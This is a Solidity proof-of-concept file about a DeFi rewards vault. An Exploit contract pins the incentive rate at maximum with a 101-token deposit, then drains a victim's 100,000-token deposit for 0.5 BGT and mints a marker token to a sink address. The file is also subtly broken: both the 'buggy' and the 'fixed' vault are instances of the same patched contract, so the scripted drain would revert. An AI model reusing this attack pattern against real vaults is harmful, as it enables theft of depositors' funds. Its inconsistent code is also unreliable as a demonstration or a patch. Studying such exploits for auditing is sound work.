// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;

/*  Patched RewardsVault.addIncentive: while amountRemaining is not 0, the
    caller must pass the stored incentiveRate. Any other rate, including an
    increase, reverts with "rate". The rate is reset only when remaining is 0
    and the new rate is at least MIN_INCENTIVE_RATE. addIncentive stays
    permissionless. A 101-token pin at MAX still stores that rate, but the
    later 100,000-token deposit at rate 100 then reverts, so one 0.5 BGT
    block cannot pay 100,101. An honest first deposit at rate 100 still
    stores that rate, and a later caller cannot raise it while tokens remain.
    Control path: the same 0.5 BGT pays 50 tokens at rate 100. */

contract Incentive {
    string public symbol = "INC";
    uint8 public decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract RewardsVault {
    uint256 public constant PRECISION = 1e18;
    uint256 public constant MAX_RATE = 1e36;
    uint256 public constant MIN_INCENTIVE_RATE = 100 ether;
    Incentive public token;
    uint256 public incentiveRateStored;
    uint256 public amountRemaining;

    constructor(address _token) {
        token = Incentive(_token);
    }

    function addIncentive(uint256 amount, uint256 incentiveRate) external {
        require(incentiveRate <= MAX_RATE, "max");
        require(token.transferFrom(msg.sender, address(this), amount), "pull");
        // FIX: reset the rate only when remaining is 0. While inventory remains,
        // only the stored rate is accepted; any other rate reverts with "rate".
        if (amountRemaining == 0) {
            if (incentiveRate >= MIN_INCENTIVE_RATE) {
                incentiveRateStored = incentiveRate;
            }
        } else if (incentiveRate == incentiveRateStored) {
            incentiveRateStored = incentiveRate;
        } else {
            revert("rate");
        }
        amountRemaining += amount;
    }

    function distributeFor(uint256 bgtEmitted) external returns (uint256 amount) {
        amount = bgtEmitted * incentiveRateStored / PRECISION;
        if (amount > amountRemaining) amount = amountRemaining;
        amountRemaining -= amount;
        require(token.transfer(msg.sender, amount), "pay");
    }
}

contract Harm {
    string public symbol = "SIPHON";
    uint8 public decimals = 18;
    mapping(address => uint256) public balanceOf;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }
}

contract Exploit {
    uint256 public constant ATTACK_AMT = 101 ether;
    uint256 public constant VICTIM_AMT = 100_000 ether;
    uint256 public constant VICTIM_RATE = 100 ether;
    uint256 public constant BGT = 0.5 ether;
    uint256 public constant MAX_RATE = 1e36;
    address public constant SINK = 0x000000000000000000000000000000000000D00d;

    Harm public harm;
    Incentive public token;
    RewardsVault public buggy;
    RewardsVault public fixedVault;

    uint256 public rateAfterSandwich;
    uint256 public remaining;
    uint256 public drained;
    uint256 public fairPaid;
    uint256 public extra;

    constructor() {
        harm = new Harm();
        token = new Incentive();
        buggy = new RewardsVault(address(token));
        fixedVault = new RewardsVault(address(token));
        token.mint(address(this), ATTACK_AMT + VICTIM_AMT + ATTACK_AMT + VICTIM_AMT);
        token.approve(address(buggy), type(uint256).max);
        token.approve(address(fixedVault), type(uint256).max);
    }

    function run() external {
        require(buggy.amountRemaining() == 0, "empty");
        buggy.addIncentive(ATTACK_AMT, MAX_RATE);
        require(buggy.incentiveRateStored() == MAX_RATE, "pinned");
        require(buggy.amountRemaining() == ATTACK_AMT, "dust deposit");
        buggy.addIncentive(VICTIM_AMT, VICTIM_RATE);
        rateAfterSandwich = buggy.incentiveRateStored();
        require(rateAfterSandwich == MAX_RATE, "rate stuck");
        remaining = buggy.amountRemaining();
        require(remaining == ATTACK_AMT + VICTIM_AMT, "pot");
        drained = buggy.distributeFor(BGT);
        require(drained == ATTACK_AMT + VICTIM_AMT, "drained");
        require(token.balanceOf(address(buggy)) == 0, "vault empty");
        fixedVault.addIncentive(VICTIM_AMT, VICTIM_RATE);
        require(fixedVault.incentiveRateStored() == VICTIM_RATE, "fair rate");
        fairPaid = fixedVault.distributeFor(BGT);
        require(fairPaid == 50 ether, "fair");
        extra = drained - fairPaid;
        require(extra == 100_051 ether, "extra");
        harm.mint(SINK, drained);
        require(harm.balanceOf(SINK) == drained, "marked");
    }
}
